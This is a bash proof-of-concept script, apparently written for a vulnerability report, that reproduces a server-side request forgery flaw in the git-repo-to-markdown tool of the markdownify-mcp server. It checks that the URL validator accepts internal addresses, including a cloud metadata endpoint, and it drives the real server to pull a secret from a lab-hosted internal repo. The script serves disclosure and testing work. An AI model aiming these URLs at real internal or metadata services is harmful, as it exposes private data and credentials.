#!/usr/bin/env bash
# MARKITDOWNIFY-2026-01 — SSRF in git-repo-to-markdown (zcaceres/markdownify-mcp)
#
# Two-stage reproduction:
#   Stage A (this script): validator acceptance + repomix-level connection proof
#   Stage B (mcp-call.ts):  full end-to-end — spawns the REAL MCP server and
#                           invokes git-repo-to-markdown over stdio JSON-RPC,
#                           asserting the internal repo's secret comes back
#                           in the tool result.
#
# Prerequisites:
#   - clone of zcaceres/markdownify-mcp with deps installed (bun install)
#   - bun on PATH
#   - an "internal" git repo reachable over https — see evidence/git-http-backend-poc.md
#     for the lab setup used (git-http-backend on 127.0.0.1:18443 serving a repo
#     whose secrets.env contains INTERNAL-SECRET-12345)
#
# Usage: ./poc.sh [path-to-markdownify-mcp-clone] [repo-url]
# Exit 0 = vulnerability reproduced end-to-end.

set -euo pipefail

TARGET="${1:-$HOME/ResearchAIRedTeam/markdownify-mcp}"
REPO_URL="${2:-https://127.0.0.1:18443/o/internal.git}"
HERE="$(cd "$(dirname "$0")" && pwd)"

echo "[*] Target: $TARGET"
echo "[*] Repo URL (attacker-controlled, points at 'internal' host): $REPO_URL"
cd "$TARGET"

echo
echo "=== Stage A1: repomix isValidRemoteValue accepts internal destinations ==="
node --input-type=module -e "
import { isValidRemoteValue } from 'repomix';
const bad = [
  'https://127.0.0.1/owner/repo',
  'https://169.254.169.254/latest/meta-data/x/y',
  'https://localhost:3000/gitea/user/repo',
  'https://10.0.0.5/internal/repo.git',
];
let fail = 0;
for (const u of bad) {
  const ok = isValidRemoteValue(u);
  console.log((ok ? 'ACCEPTED ' : 'rejected ') + u);
  if (!ok) fail++;
}
if (fail) { console.error('FAIL'); process.exit(1); }
console.log('OK: internal destinations accepted');
"

echo
echo "=== Stage A2: validateRepoUrl performs no destination check ==="
echo "(src/utils.ts:71-87 — scheme check only; no private-ip call exists in the"
echo " function body, unlike validateUrl at utils.ts:59-69 used by safeFetch)"
grep -n "is_ip_private\|private" src/utils.ts | sed 's/^/    /'

echo
echo "=== Stage B: end-to-end MCP tools/call ==="
echo "[*] spawning real server: bun src/index.ts (cwd=$TARGET)"
echo "[*] invoking git-repo-to-markdown {url: $REPO_URL}"
bun "$HERE/mcp-call.ts" "$TARGET" "$REPO_URL"
